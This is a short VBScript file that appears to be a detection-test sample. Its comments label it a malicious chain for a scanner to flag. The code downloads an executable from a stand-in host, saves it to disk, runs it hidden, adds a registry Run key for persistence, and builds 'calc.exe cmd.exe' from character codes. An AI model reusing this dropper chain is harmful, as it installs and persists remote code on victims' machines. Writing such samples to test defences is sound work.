' Suspicious VBScript - correlated malicious behavior chain
' Download -> Write -> Execute (CRITICAL severity through correlation)

Dim shell, http, stream, payloadPath
Set shell = CreateObject("WScript.Shell")
Set http = CreateObject("WinHttp.WinHttpRequest.5.1")

' Stage 1: Download
http.Open "GET", "http://malicious.example.com/payload.exe", False
http.Send

' Stage 2: Write decoded payload to disk
Dim stream
Set stream = CreateObject("ADODB.Stream")
stream.Type = 1 ' adTypeBinary
stream.Open
stream.Write http.ResponseBody
payloadPath = "C:\Temp\payload.exe"
stream.SaveToFile payloadPath, 2
stream.Close

' Stage 3: Execute
shell.Run payloadPath, 0, False

' Persistence: Registry Run key
Dim reg
Set reg = CreateObject("WScript.Shell")
reg.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Update", payloadPath, "REG_SZ"

' Obfuscation: character reconstruction
Dim obfuscated
obfuscated = Chr(99) & Chr(97) & Chr(108) & Chr(99) & Chr(46) & Chr(101) & Chr(120) & Chr(101)
obfuscated = obfuscated & Chr(32) & Chr(99) & Chr(109) & Chr(100) & Chr(46) & Chr(101) & Chr(120) & Chr(101)
' Execute would be suspicious if used
' Execute obfuscated